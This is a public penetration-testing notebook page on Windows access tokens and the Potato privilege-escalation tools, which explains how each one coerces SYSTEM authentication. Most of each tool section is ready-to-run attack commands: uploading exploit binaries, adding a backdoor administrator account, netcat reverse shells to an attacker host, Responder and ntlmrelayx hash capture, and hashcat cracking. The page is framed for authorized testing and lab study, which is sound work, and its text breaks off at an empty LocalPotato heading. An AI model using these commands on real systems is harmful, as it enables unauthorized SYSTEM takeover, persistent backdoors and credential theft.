# Windows Access Tokens & Potato Attacks

Windows access tokens, the Potato privilege escalation family, how each technique works, and why each command is run.

> **Public notebook:** These pages are published openly. Do not add lab flags, passwords, API keys, client data, internal hostnames, or details from an active assessment. Use placeholders such as `<TARGET_IP>`, `<USERNAME>`, and `<REDACTED>`.

> **Scope:** For authorized security testing, lab work, and defensive research only. Tool compatibility depends on OS build, patch level, available privileges, and the coercion path exposed by the target.

## Windows Access Tokens

Windows tokens are temporary keys that maintain an authenticated session so a user or process can access resources without re-entering credentials.

| Token Type | Purpose |
|---|---|
| **Delegate** | Interactive sessions (e.g., local console login, RDP) |
| **Impersonate** | Non-interactive tasks (e.g., mapping network drives, domain logon scripts) |

### Meterpreter `incognito`

```text
load incognito
list_tokens -u
impersonate_token ATTACKDEFENSE\\Administrator
getuid
```

**Why these commands:** `load incognito` loads Meterpreter's token manipulation extension; `list_tokens -u` enumerates available user tokens; `impersonate_token` swaps the session's token for the named account; `getuid` confirms the identity switch.

## Core Concept

All Potato attacks share the same fundamental primitive:

```text
SeImpersonatePrivilege  OR  SeAssignPrimaryTokenPrivilege
```

These privileges are typically held by service accounts such as:

- `IIS APPPOOL\*`
- `NT AUTHORITY\NETWORK SERVICE`
- `NT AUTHORITY\LOCAL SERVICE`
- SQL Server service accounts (`MSSQLSERVER`, `SQLSERVERAGENT`)

They are not held by standard user accounts, which is why you usually arrive here after getting a foothold via a web shell, SQL injection RCE, or similar low-privileged service exploit.

### What These Privileges Actually Mean

| Privilege | What It Allows |
|---|---|
| `SeImpersonatePrivilege` | Impersonate a client after authentication — steal tokens from connecting processes |
| `SeAssignPrimaryTokenPrivilege` | Replace the primary token of a process — launch processes as another user |

### The Universal Attack Chain

```text
Service account shell (e.g., IIS / MSSQL / web shell)
        ↓
Trick a SYSTEM-level component into authenticating to you
  (via DCOM, RPC, Named Pipe, EFS, Print Spooler, AppX, ADCS, RasMan...)
        ↓
Capture its token / NTLM authentication
        ↓
Impersonate SYSTEM → spawn SYSTEM shell
```

Every Potato variant is just a different coercion method to trigger that SYSTEM-level authentication event.

## Full Overview Table

| Attack | Core Technique | Works On | Needs CLSID | Needs Network | SeImpersonate Required | Status |
|---|---|---|---|---|---|---|
| RottenPotato | DCOM + NTLM relay | Win7 / Server 2008 | Yes | No | Yes | Deprecated |
| JuicyPotato | DCOM object abuse | Win7–Win10 ≤1803 | Yes | No | Yes | Mostly patched |
| RoguePotato | RPC + OXID resolver | Win10 1809+ / 2016+ | No | Yes | Yes | Limited use |
| PrintSpoofer | Print Spooler named pipe | Win10 / 2016+ / 2019 | No | No | Yes | Very reliable |
| SweetPotato | Multi-method (DCOM + EFS + Spooler) | Mixed | Optional | No | Yes | Flexible |
| GodPotato | NTLM reflection via RPC | Win10 1809+ / 2019 / 2022 / Win11 | No | No | Yes | Modern & reliable |
| EfsPotato | EFS RPC coercion (MS-EFSR) | Win10+ / Server 2016+ | No | No | Yes | Reliable |
| PetitPotato | EfsRpc local coercion | Win10+ / Server 2016+ | No | No | Yes | Reliable |
| PrintNotifyPotato | Print Notify RPC coercion | Win10+ / Server 2016+ | No | No | Yes | Good fallback |
| AppxPotato | AppX Deployment Service | Win10 / Win11 desktop | No | No | Yes | Desktop-focused |
| ADCSCoercePotato | ADCS HTTP enrollment coercion | Domain w/ ADCS | No | Partial | Yes | AD-specific |
| RasManPotato | RasMan RPC coercion | Win10+ / Server 2016+ | No | No | Yes | Good fallback |
| RemotePotato0 | DCOM cross-session token theft | Win10+ (multi-user) | No | Yes | Admin req. | Lateral movement |
| LocalPotato | NTLM reflection — no SeImpersonate | Win10/11 / 2019/2022 (unpatched) | No | No | No | CVE-2023-21746 |
| CandyPotato | DCOM + named pipe hybrid | Win10 / Server 2019+ | Optional | No | Yes | Modern variant |
| BravePotato | DCOM IRemUnknown2 coercion | Win10 / Server 2016+ | No | No | Yes | Niche use |
| DeadPotato | Task Scheduler / deprecated COM | Win10+ | No | No | Yes | Situational |
| MultiPotato | Multi-trigger framework | Wide range | No | No | Yes | Flexible framework |
| SigmaPotato | RPC coercion (Server 2022 focused) | Win11 / Server 2022 | No | No | Yes | Cutting edge |
| GenericPotato | SDK for custom Potato exploits | Any | Configurable | Configurable | Yes | Research/Custom |

## Tool Reference

### 1. RottenPotato

#### How It Works

RottenPotato is the original Potato exploit, discovered by FoxGlove Security. It combines DCOM activation with a local NTLM relay attack.

- The attacker process (low-privilege service account) creates a fake COM server on localhost.
- It triggers DCOM activation, which forces `NT AUTHORITY\SYSTEM` to authenticate to the fake server.
- The NTLM authentication is relayed back via a local `CreateProcessWithToken` call, capturing a SYSTEM token.
- That token is used to spawn a command as SYSTEM.

> **Deprecated.** Unreliable on modern systems. Historical reference only — use JuicyPotato or later variants.

#### Requirements

- `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`
- DCOM enabled, NTLM enabled
- Windows 7 / Server 2008

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Check OS
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

:: 3. Upload RottenPotato.exe to C:\Windows\Temp\

:: 4. Spawn cmd as SYSTEM
RottenPotato.exe -t * -p C:\Windows\System32\cmd.exe

:: 5. Or run a reverse shell
RottenPotato.exe -t * -p C:\Windows\System32\cmd.exe -a "/c powershell -e <base64_payload>"
```

From Meterpreter:

```text
meterpreter > upload /path/to/RottenPotato.exe C:\\Windows\\Temp\\rp.exe
meterpreter > execute -f C:\\Windows\\Temp\\rp.exe -a "-t * -p cmd.exe"
```

#### Why these commands

`whoami /priv` confirms `SeImpersonatePrivilege`, and `systeminfo` checks whether the target is an old Windows build where the DCOM/NTLM relay path is still viable. RottenPotato is given a program and arguments (`-p`, `-a`) to launch after it relays the SYSTEM authentication; `-t *` tries both token-creation APIs. The Meterpreter commands are just the upload/execute wrapper for running RottenPotato from an existing session.

### 2. JuicyPotato

#### How It Works

JuicyPotato removes the Metasploit dependency from RottenPotato. It:

- Uses a CLSID (COM class identifier) to activate a COM object that runs as SYSTEM.
- Sets up a fake local COM server on a configurable port.
- The SYSTEM COM object authenticates to the fake server.
- The NTLM auth is used to impersonate SYSTEM and execute a command.
- CLSIDs are OS-specific — different builds have different working CLSIDs. You may need to try several.

Finding valid CLSIDs:

```powershell
# Enumerate CLSIDs on the target
Get-ItemProperty -Path "HKLM:\SOFTWARE\Classes\CLSID\*" | Select-Object PSChildName

# Or use GetCLSID.ps1 from the JuicyPotato repo
# Full list per OS: https://github.com/ohpe/juicy-potato/tree/master/CLSID
```

#### Requirements

- `SeImpersonatePrivilege`
- Valid CLSID for the target OS
- DCOM enabled
- Windows 7 / 8 / 10 ≤1803, Server 2008 / 2012 / 2016

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Check OS version
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

:: 3. Upload JuicyPotato.exe to C:\Windows\Temp\

:: 4. Add a user
JuicyPotato.exe -t * -p cmd.exe -a "/c net user hacker P@ssw0rd! /add" -l 9999 -c {CLSID}
JuicyPotato.exe -t * -p cmd.exe -a "/c net localgroup administrators hacker /add" -l 9999 -c {CLSID}

:: 5. Reverse shell
JuicyPotato.exe -t * -p C:\Windows\Temp\shell.exe -l 9999 -c {CLSID}

:: Common CLSIDs:
::   Server 2016:  {4991D34B-80A1-4291-83B6-3328366B9097}
::   Win10 1803:   {F7FD3FD6-9994-452D-8DA7-9A8FD87AEEF4}
```

| Flag | Meaning |
|---|---|
| `-t *` | Try both `CreateProcessWithToken` and `CreateProcessAsUser` |
| `-p` | Program to execute |
| `-a` | Arguments |
| `-l` | Local port for fake COM server (any free port) |
| `-c` | CLSID |

Additional examples:

```cmd
.\JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotato.exe -l 1337 -p C:\shell.exe -c {e60687f7-01a1-40aa-86ac-db1cbf673334} -t *
```

#### Why these commands

`whoami /priv` confirms the token has `SeImpersonatePrivilege`, and the OS check tells you which CLSID set to use. `-c {CLSID}` selects a COM object that runs as SYSTEM; `-l 9999` opens the local listener that receives that SYSTEM authentication. `-t *` tells JuicyPotato to try both `CreateProcessWithToken` and `CreateProcessAsUser`, while `-p` and `-a` define the program and arguments to run as SYSTEM. Test with `whoami` before adding a user or launching a reverse shell.

### 3. RoguePotato

#### How It Works

Designed after the JuicyPotato patch (Win10 1809+). Instead of DCOM, it abuses the OXID resolver — the RPC component that resolves remote COM object addresses.

- Attacker sets up a fake RPC/OXID server on their own machine.
- On the target, a COM activation is triggered pointing to the attacker's fake OXID resolver.
- Windows resolves the OXID and authenticates — triggering NTLM to the attacker.
- Attacker relays auth locally via named pipe, capturing the SYSTEM token.
- Requires TCP 135 connectivity from target → attacker. Firewalled environments will block this.

#### Requirements

- `SeImpersonatePrivilege`
- Network access: target → attacker TCP 135
- `socat` on attacker side
- Windows 10 1809+ / Server 2016+

#### Steps

On the attacker machine:

```bash
# === Attacker Machine ===
socat tcp-listen:135,reuseaddr,fork tcp:127.0.0.1:9999 &
nc -lvnp 4444
```

> Some RoguePotato setups forward TCP 135 to the target's `-l` listener (`VICTIM_IP:9999`) rather than `127.0.0.1:9999`; confirm the syntax for the version in use.

On the target machine:

```cmd
:: === Target Machine ===
:: Upload RoguePotato.exe

RoguePotato.exe -r <ATTACKER_IP> -e "C:\Windows\Temp\shell.exe" -l 9999

:: Add user instead:
RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c net user hacker P@ss1 /add && net localgroup administrators hacker /add" -l 9999
```

Additional commands:

```bash
# On attacker machine
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

```cmd
.\RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c net user hacker Pass@123 /add" -l 9999
```

#### Why these commands

The target's COM activation uses its OXID resolver to reach the fake resolver on the attacker's TCP 135. `socat` listens on 135 and forwards the connection to the RoguePotato listener (`-l 9999`), letting RoguePotato relay the SYSTEM authentication into a named-pipe impersonation. `-r <ATTACKER_IP>` tells the target where the fake OXID resolver is, and `-e` is the command to run as SYSTEM. `nc -lvnp 4444` catches a reverse shell; an alternate variant forwards `socat` to `<VICTIM_IP>:9999` to match a listener bound on the target.

### 4. PrintSpoofer

#### How It Works

Abuses the Windows Print Spooler service via named pipe impersonation — no DCOM or CLSID required.

- PrintSpoofer creates a custom named pipe mimicking `\\.\pipe\LOCALPIPE\pipe\spoolss`.
- It calls the Spooler's `ImpersonatePrinterClient` RPC function, triggering the Spooler (SYSTEM) to connect.
- `ImpersonateNamedPipeClient()` captures the SYSTEM token from the connecting Spooler.
- SYSTEM token used to execute commands.
- One of the most reliable modern methods — no DCOM, no CLSID, no network.

#### Requirements

- `SeImpersonatePrivilege`
- Print Spooler service running (`sc query spooler`)
- Windows 10 / Server 2016 / 2019

#### Steps

```cmd
:: 1. Confirm privilege and Spooler status
whoami /priv
sc query spooler   :: Look for STATE: 4  RUNNING

:: 2. Upload PrintSpoofer.exe

:: 3. Test (confirm SYSTEM)
PrintSpoofer.exe -c "whoami"

:: 4. Interactive shell (if PTY available)
PrintSpoofer.exe -i -c cmd

:: 5. Add user
PrintSpoofer.exe -c "net user hacker P@ssw0rd! /add"
PrintSpoofer.exe -c "net localgroup administrators hacker /add"

:: 6. Reverse shell
PrintSpoofer.exe -c "C:\Windows\Temp\shell.exe"

:: 7. Non-interactive / web shell — chain commands
PrintSpoofer.exe -c "cmd /c net user hacker P@ss1! /add && net localgroup administrators hacker /add"
```

Additional examples:

```cmd
.\PrintSpoofer.exe -i -c cmd.exe
.\PrintSpoofer.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### Why these commands

`sc query spooler` verifies that the Print Spooler service is running — the service that will connect to PrintSpoofer's fake named pipe. `-c` runs a command with the captured SYSTEM token via `ImpersonateNamedPipeClient()`, and `-i` asks for an interactive console. Start with a harmless `whoami` to confirm SYSTEM, then add an account or launch a payload. If the Spooler is stopped, PrintSpoofer cannot make the connection; use PrintNotifyPotato or GodPotato instead.

### 5. SweetPotato

#### How It Works

SweetPotato is an all-in-one wrapper that bundles multiple coercion methods and tries them automatically:

- PrintSpoofer path — named pipe via Spooler
- DCOM path — similar to JuicyPotato
- EfsRpc path — EFS RPC coercion

It auto-selects based on what's available, ideal when you're unsure about the target environment.

#### Requirements

- `SeImpersonatePrivilege`
- Method-dependent (auto-probes)

#### Steps

```cmd
:: 1. Upload SweetPotato.exe

:: 2. Auto-mode (try everything)
SweetPotato.exe -a "whoami"

:: 3. Specific payload
SweetPotato.exe -a "net user hacker P@ssw0rd! /add"
SweetPotato.exe -a "C:\Windows\Temp\shell.exe"

:: 4. Force a specific method
SweetPotato.exe -e EfsPotato    -a "cmd /c whoami"
SweetPotato.exe -e PrintSpoofer -a "cmd /c whoami"
SweetPotato.exe -e DCOM         -a "cmd /c whoami"

:: 5. Interactive shell
SweetPotato.exe -a "cmd" -i
```

Additional examples:

```cmd
.\SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
.\SweetPotato.exe -p cmd.exe -e EfsRpc
```

#### Why these commands

`-a` supplies the command and arguments SweetPotato should run as SYSTEM; `-e` forces a specific coercion engine (`EfsPotato`, `PrintSpoofer`, `DCOM`, `WinRM`, or `EfsRpc`) when auto-detection picks the wrong path. In auto mode, `SweetPotato.exe -a "whoami"` probes the available methods and uses one that succeeds. `-i` requests an interactive shell, and the `-p nc.exe -a ...` form launches a custom payload through the selected engine.

### 6. GodPotato

#### How It Works

The most modern and universal Potato. Abuses NTLM reflection over RPC targeting the `IRemUnknown2` OXID interface — entirely local, no external server needed.

- Creates a local fake COM server.
- Triggers SYSTEM-level COM activation via the local OXID interface.
- SYSTEM authenticates to the fake server locally.
- NTLM auth is reflected back to impersonate SYSTEM and run a command.
- No CLSID, no network, works on fully patched Win10/11/Server 2022.

#### Requirements

- `SeImpersonatePrivilege`
- NTLM enabled (default), RPC running (default)
- Windows 10 1809+ / Server 2019 / Server 2022 / Windows 11

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Test — confirm SYSTEM
GodPotato.exe -cmd "cmd /c whoami"

:: 3. Add backdoor user
GodPotato.exe -cmd "cmd /c net user hacker P@ssw0rd! /add"
GodPotato.exe -cmd "cmd /c net localgroup administrators hacker /add"

:: 4. Reverse shell
GodPotato.exe -cmd "C:\Windows\Temp\shell.exe"

:: 5. Netcat reverse shell
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\nc.exe <ATTACKER_IP> 4444 -e cmd.exe"
```

On the attacker:

```bash
nc -lvnp 4444
```

Additional examples:

```cmd
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "cmd /c net user hacker Pass@123 /add && net localgroup administrators hacker /add"
.\GodPotato.exe -cmd "cmd /c nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### Why these commands

`-cmd` is the required switch containing the command GodPotato executes as SYSTEM. Run `cmd /c whoami` first to prove the token is SYSTEM before making changes. The account commands separate `net user ... /add` and `net localgroup administrators ... /add` so each step is visible; the combined one-liner and `nc.exe` variant perform account creation or a reverse shell in one SYSTEM execution.

### 7. EfsPotato

#### How It Works

EfsPotato abuses the Encrypting File System Remote Protocol (MS-EFSR) — specifically the `EfsRpcOpenFileRaw` or `EfsRpcEncryptFileSrv` RPC calls — to coerce the local SYSTEM account into authenticating to an attacker-controlled named pipe.

- Attacker creates a local fake named pipe (e.g., `\\.\pipe\evil\pipe\srvsvc`).
- Calls an EFSR RPC function with a UNC path pointing to the fake pipe: `\\127.0.0.1/pipe/evil/pipe/srvsvc\whatever`
- The EFS service (lsass, running as SYSTEM) attempts to access the UNC path and authenticates.
- `ImpersonateNamedPipeClient()` captures the SYSTEM token.
- SYSTEM command executed.
- This is the local adaptation of the PetitPotam domain coercion technique. Works even when Print Spooler is disabled — it targets EFS via lsass instead.

#### Requirements

- `SeImpersonatePrivilege`
- EFS/MS-EFSR interface accessible (default — routes through lsass even when EfsVc is stopped)
- Windows 10 / Server 2016 / 2019 / 2022

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Upload EfsPotato.exe (or use SweetPotato with -e EfsPotato)

:: 3. Test execution
EfsPotato.exe whoami

:: 4. Add user
EfsPotato.exe "cmd /c net user hacker P@ssw0rd! /add"
EfsPotato.exe "cmd /c net localgroup administrators hacker /add"

:: 5. Reverse shell
EfsPotato.exe "C:\Windows\Temp\shell.exe"

:: 6. Via SweetPotato (same technique, different wrapper)
SweetPotato.exe -e EfsPotato -a "C:\Windows\Temp\shell.exe"
```

If it fails:

```cmd
:: EFS RPC calls can be blocked by GPO (DisableEfsRpcEncryptFileSrv registry key)
:: Check: reg query HKLM\SYSTEM\CurrentControlSet\Services\EfsRpc
:: If blocked → fall back to RasManPotato or GodPotato
```

#### Why these commands

EfsPotato takes the command as a positional argument, unlike tools that use `-c` or `-cmd`. The call triggers the EFS/MS-EFSR RPC path, which makes the SYSTEM EFS/lsass service authenticate to the fake named pipe and lets EfsPotato run `whoami` under the impersonated token. Use `cmd /c` when the payload contains multiple commands or shell operators. If the EFSR RPC is blocked by GPO, switch to RasManPotato or GodPotato.

### 8. PetitPotato

#### How It Works

PetitPotato is the local privilege escalation adaptation of PetitPotam (by topotam). PetitPotam was originally a domain-level attack (forcing DCs to authenticate to an attacker), but PetitPotato redirects that coercion locally for SYSTEM impersonation.

It specifically uses the `EfsRpcOpenFileRaw` MS-EFSR call to cause the local SYSTEM process to authenticate to a named pipe under attacker control:

```text
Caller → EfsRpcOpenFileRaw("\\127.0.0.1/pipe/attacker_pipe\something")
    → lsass / EFS service resolves UNC path
    → Connects to attacker's named pipe as SYSTEM
    → ImpersonateNamedPipeClient() → SYSTEM token
```

Difference from EfsPotato: PetitPotato focuses on the named pipe coercion path derived directly from the PetitPotam PoC. EfsPotato may use different MS-EFSR function variants. In practice both are closely related and both are bundled in SweetPotato.

#### Requirements

- `SeImpersonatePrivilege`
- MS-EFSR interface accessible locally (default)
- Windows 10 / Server 2016 / 2019 / 2022

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Upload PetitPotato.exe

:: 3. Test
PetitPotato.exe -p "cmd /c whoami"

:: 4. Add user
PetitPotato.exe -p "cmd /c net user hacker P@ssw0rd! /add"
PetitPotato.exe -p "cmd /c net localgroup administrators hacker /add"

:: 5. Reverse shell
PetitPotato.exe -p "C:\Windows\Temp\shell.exe"

:: 6. One-liner for web shells
PetitPotato.exe -p "cmd /c net user hacker P@ss1! /add && net localgroup administrators hacker /add"
```

If EFS-based coercion fails, fall back to GodPotato or PrintSpoofer. EFS methods can be disabled via Group Policy (`DisableEfsRpcEncryptFileSrv`).

#### Why these commands

`-p` supplies the command PetitPotato executes after the local EFS RPC call causes SYSTEM to authenticate to the attacker's named pipe. Test with `whoami` before adding an account or running a reverse shell. EfsPotato and PetitPotato both target MS-EFSR but use different call paths; if EFS coercion is blocked or patched, fall back to GodPotato or PrintSpoofer.

### 9. PrintNotifyPotato

#### How It Works

PrintNotifyPotato targets the Print Notify RPC interface — a distinct interface from the Print Spooler (`spoolsv.exe`). While PrintSpoofer abuses `spoolsv.exe`, this exploit targets the `IRemoteWinspool` / Print Notify endpoint.

- Attacker creates a fake named pipe.
- Calls the Print Notify RPC interface with a path pointing to the fake pipe.
- The Print Notify service (running as SYSTEM) connects to the pipe.
- SYSTEM token is captured via `ImpersonateNamedPipeClient()`.
- Key advantage over PrintSpoofer: This works even if the Print Spooler (`spoolsv.exe`) is disabled — a common hardening measure. Print Notify is a separate and often-overlooked endpoint that remains accessible.

#### Requirements

- `SeImpersonatePrivilege`
- Print Notify interface accessible (part of Windows print subsystem, separate from Spooler)
- Windows 10 / Server 2016 / 2019 / 2022

#### Steps

```cmd
:: 1. Confirm privilege
whoami /priv

:: 2. Verify Spooler is disabled (proving this method is needed)
sc query spooler   :: STOPPED = use this instead of PrintSpoofer

:: 3. Upload PrintNotifyPotato.exe

:: 4. Test
PrintNotifyPotato.exe -c "whoami"

:: 5. Add user
PrintNotifyPotato.exe -c "net user hacker P@ssw0rd! /add"
PrintNotifyPotato.exe -c "net localgroup administrators hacker /add"

:: 6. Reverse shell
PrintNotifyPotato.exe -c "C:\Windows\Temp\shell.exe"
```

#### Why these commands

`sc query spooler` confirms that the Print Spooler is stopped, which is the situation where PrintNotifyPotato is useful because it targets the separate Print Notify RPC interface instead of `spoolsv.exe`. `-c` is the command executed after the Print Notify service connects to the fake pipe and its SYSTEM token is captured. Test with `whoami` first, then add the account or run a payload; if Print Notify is also unavailable, use RasManPotato or GodPotato.

### 10. AppxPotato

#### How It Works

AppxPotato abuses the AppX Deployment Service (AppXSvc) — the Windows component responsible for installing and managing Windows Store (UWP) applications.

- AppXSvc runs as `NT AUTHORITY\SYSTEM`.
- AppxPotato triggers AppXSvc to initiate a COM activation or pipe connection the attacker controls.
- AppXSvc connects to the attacker's fake named pipe as SYSTEM.
- SYSTEM token is captured and impersonated.
- This attack targets a service that is always present on Windows 10/11 desktop editions (Windows Store is always installed), making it very reliable for workstation targets.

#### Requirements

- `SeImpersonatePrivilege`
- AppX Deployment Service running (`AppXSvc`)
- Windows 10 / Windows 11 (desktop editions)

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Verify AppXSvc is running
sc query AppXSvc   :: STATE: 4 RUNNING

:: 3. Upload AppxPotato.exe

:: 4. Test
AppxPotato.exe "whoami"

:: 5. Add user
AppxPotato.exe "cmd /c net user hacker P@ssw0rd! /add"
AppxPotato.exe "cmd /c net localgroup administrators hacker /add"

:: 6. Reverse shell
AppxPotato.exe "C:\Windows\Temp\shell.exe"
```

AppXSvc may be disabled on Server editions (Server Core, hardened installs). Primarily relevant on desktop Windows 10/11.

#### Why these commands

`sc query AppXSvc` verifies that the AppX Deployment Service is running, since AppXSvc is the SYSTEM service AppxPotato coerces into connecting to the attacker's named pipe. The executable accepts the command as a positional argument. Test with `whoami` before adding an account or running a payload. AppXSvc is normally present on desktop Windows 10/11, but it is often absent or disabled on Server editions.

### 11. ADCSCoercePotato

#### How It Works

ADCSCoercePotato combines Active Directory Certificate Services (ADCS) coercion with local privilege escalation. In domain environments where ADCS is deployed with HTTP enrollment endpoints, it abuses the `certsrv` web interface to trigger NTLM authentication from SYSTEM.

- Identifies an accessible ADCS HTTP enrollment endpoint on the CA server.
- Triggers the local SYSTEM account to authenticate to it via HTTP NTLM.
- Relays that NTLM authentication to a local privileged endpoint (named pipe or similar).
- Captures and impersonates the SYSTEM token.
- This is particularly powerful in AD environments because ADCS HTTP (non-HTTPS, no EPA enforced) is common — the same infrastructure enabling ESC8 attacks also enables this local relay for privesc.

#### Requirements

- `SeImpersonatePrivilege`
- Domain-joined machine with ADCS HTTP enrollment accessible (`http://<CA>/certsrv/`)
- NTLM enabled on the ADCS endpoint (no HTTPS + EPA enforcement)

#### Steps

```cmd
:: 1. Confirm privileges and domain membership
whoami /priv
whoami /fqdn

:: 2. Identify ADCS server
certutil -config - -ping
:: Or enumerate from domain:
nltest /dclist:<domain>

:: 3. Verify HTTP enrollment is accessible
curl -v http://<CA_SERVER>/certsrv/
:: Auth prompt (401 with NTLM) = vulnerable

:: 4. Upload ADCSCoercePotato.exe

:: 5. Execute with CA server hostname/IP
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c whoami"
ADCSCoercePotato.exe -t <CA_SERVER> -c "net user hacker P@ssw0rd! /add"
ADCSCoercePotato.exe -t <CA_SERVER> -c "net localgroup administrators hacker /add"
ADCSCoercePotato.exe -t <CA_SERVER> -c "C:\Windows\Temp\shell.exe"
```

Enumerate the CA from the domain (PowerShell):

```powershell
# Find ADCS servers
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().FindAllDomainControllers()
# Or use certutil / LDAP query for CA enrollment endpoints
certutil -CA
```

If you're already doing ADCS ESC attacks (Certipy / Certify), this attack targets the same infrastructure. ESC8 = domain-level relay; ADCSCoercePotato = local privesc relay.

#### Why these commands

`whoami /fqdn` confirms domain membership, and `certutil -config - -ping` or `nltest` locates the CA. `curl http://<CA_SERVER>/certsrv/` checks whether HTTP enrollment is reachable and prompts for NTLM, which is the coercion surface. `-t <CA_SERVER>` selects the CA and `-c` supplies the command to run as SYSTEM after the local NTLM authentication is relayed. Use it only in AD environments with an ADCS HTTP enrollment endpoint; ESC8 and this attack share the same underlying HTTP enrollment weakness.

### 12. RasManPotato

#### How It Works

RasManPotato abuses the Remote Access Connection Manager (RasMan) service — the component responsible for managing VPN and dial-up connections in Windows.

- RasMan runs as `NT AUTHORITY\SYSTEM`.
- RasManPotato calls specific RasMan RPC interfaces with crafted parameters pointing to an attacker-controlled named pipe.
- RasMan connects to the attacker's named pipe as SYSTEM during RPC call resolution.
- `ImpersonateNamedPipeClient()` captures the SYSTEM token.
- When to use this: Ideal fallback when Print Spooler is disabled AND EFS-based methods fail. RasMan is usually running even on hardened servers that have disabled printing and EFS.

#### Requirements

- `SeImpersonatePrivilege`
- RasMan service running
- Windows 10 / Server 2012 / 2016 / 2019

#### Steps

```cmd
:: 1. Confirm privileges
whoami /priv

:: 2. Check RasMan service
sc query RasMan

:: If needed, start it (may require permission)
sc start RasMan

:: 3. Upload RasManPotato.exe (also available in MultiPotato)

:: 4. Test
RasManPotato.exe -c "whoami"

:: 5. Add user
RasManPotato.exe -c "net user hacker P@ssw0rd! /add"
RasManPotato.exe -c "net localgroup administrators hacker /add"

:: 6. Reverse shell
RasManPotato.exe -c "C:\Windows\Temp\shell.exe"
```

#### Why these commands

`sc query RasMan` checks the Remote Access Connection Manager service, and `sc start RasMan` attempts to start it if stopped. `-c` is the command executed as SYSTEM after RasMan is coerced into connecting to the attacker's named pipe. Test with `whoami` before creating an account. RasManPotato is a fallback for hardened hosts where both the Print Spooler and EFS coercion paths are blocked.

### 13. RemotePotato0

#### How It Works

RemotePotato0 (by antonioCoco) is fundamentally different from all other Potatos. Instead of escalating to SYSTEM, it steals the NTLM hash of another logged-in user (such as a domain admin with an active RDP session).

- Requires a local SYSTEM or admin shell (from another Potato or other privesc — this is post-SYSTEM).
- Enumerates active sessions on the machine — identifies Session 1+ (logged-in users).
- Creates a DCOM activation in the context of that remote session.
- The logged-in user's process (e.g., domain admin) is triggered to authenticate to a fake NTLM server.
- Captures the NTLMv2 hash of that user.
- Hash is cracked offline or used for Pass-the-Hash / lateral movement.

Use case: You've escalated to SYSTEM on a box. A domain admin has an RDP session open. RemotePotato0 steals their hash for domain escalation.

#### Requirements

- Local SYSTEM or Administrator (not just `SeImpersonate` — this is a post-exploitation/lateral movement tool)
- Another user must have an active session (e.g., domain admin via RDP)
- Network reachability: target → attacker for NTLM capture
- Windows 10 / Server 2016+

#### Steps

On the attacker machine:

```bash
# === Attacker Machine ===
# Start Responder to capture NTLMv2 hash
sudo responder -I eth0 -v

# Or use ntlmrelayx for direct relay
sudo ntlmrelayx.py -t ldap://<DC_IP> --no-http-server -smb2support
```

On the target machine (as SYSTEM/Admin):

```cmd
:: === Target Machine (as SYSTEM/Admin) ===

:: 1. Check who is logged in
query session
query user

:: 2. Upload RemotePotato0.exe

:: 3. Trigger hash capture targeting Session 1 (the RDP user)
::    -m 0 = NTLM hash capture mode
::    -s 1 = target session ID (from query session output)
RemotePotato0.exe -m 0 -r <ATTACKER_IP> -x <ATTACKER_IP> -p 9998 -s 1
```

| Flag | Meaning |
|---|---|
| `-m 0` | Capture NTLMv2 hash mode |
| `-r` | Attacker IP (where Responder listens) |
| `-x` | Attacker IP for OXID resolution |
| `-p` | Local port for fake server |
| `-s` | Session ID to target |

After capturing the hash:

```bash
# Crack with hashcat
hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt

# Or relay with ntlmrelayx (no cracking needed)
```

> **Note:** This is a lateral movement tool, not a local privesc. You need SYSTEM already. Use it to escalate from local SYSTEM → domain admin.

#### Why these commands

`query session` and `query user` identify an active session ID belonging to another logged-in user, such as a domain admin. Responder or `ntlmrelayx` on the attacker side captures or relays the NTLM authentication. `-m 0` selects NTLMv2 hash-capture mode, `-r` is the attacker capture IP, `-x` is the attacker OXID resolver IP, `-p 9998` is the fake server port, and `-s 1` targets session 1. `hashcat -m 5600` then cracks the captured NTLMv2 hash offline.

### 14. LocalPotato

#### How It Works

LocalPotato (CVE-2023-21746) is unique — it does **not** require `SeImpersonatePrivilege`. It exploits an NTLM reflection vulnerability in the Windows Storage Broker COM component.

- A low-privileged (standard) user triggers an NTLM authentication from the local SYSTEM process via the `IStorageSecurityEditor` COM interface.
- The NTLM auth is reflected back to a local privileged endpoint (named pipe or DCOM).
- SYSTEM-level code execution is achieved without any impersonation privilege.

Why this is special: Every other Potato requires `SeImpersonatePrivilege` (typically only held by service accounts). LocalPotato can work from a standard interactive user account on an unpatched system.

Patch status: Patched in the January 2023 Patch Tuesday (`KB5022282` and related). Unpatched systems remain vulnerable.

#### Requirements

- Standard user account — no special privileges required
- Unpatched Windows 10 / 11 / Server 2019 / 2022 (pre-January 2023 patches)

#### Steps

```cmd
:: 1. Check current user (doesn't need to be a service account)
whoami
whoami /priv   :: SeImpersonate NOT required for this one

:: 2. Check if patched
wmic qfe list | findstr 5022282
:: If result found → patched → won't work

:: 3. Upload LocalPotato.exe

:: 4. Test — confirm SYSTEM
LocalPotato.exe -i whoami

:: 5. Add user
LocalPotato.exe -i "cmd /c net user hacker P@ssw0rd! /add"
LocalPotato.exe -i "cmd /c net localgroup administrators hacker /add"

:: 6. Reverse shell
LocalPotato.exe -i C:\Windows\Temp\shell.exe
```

If you have a standard user shell (not a service account) on an unpatched system, try LocalPotato first — it's the only Potato that works from that position.

#### Why these commands

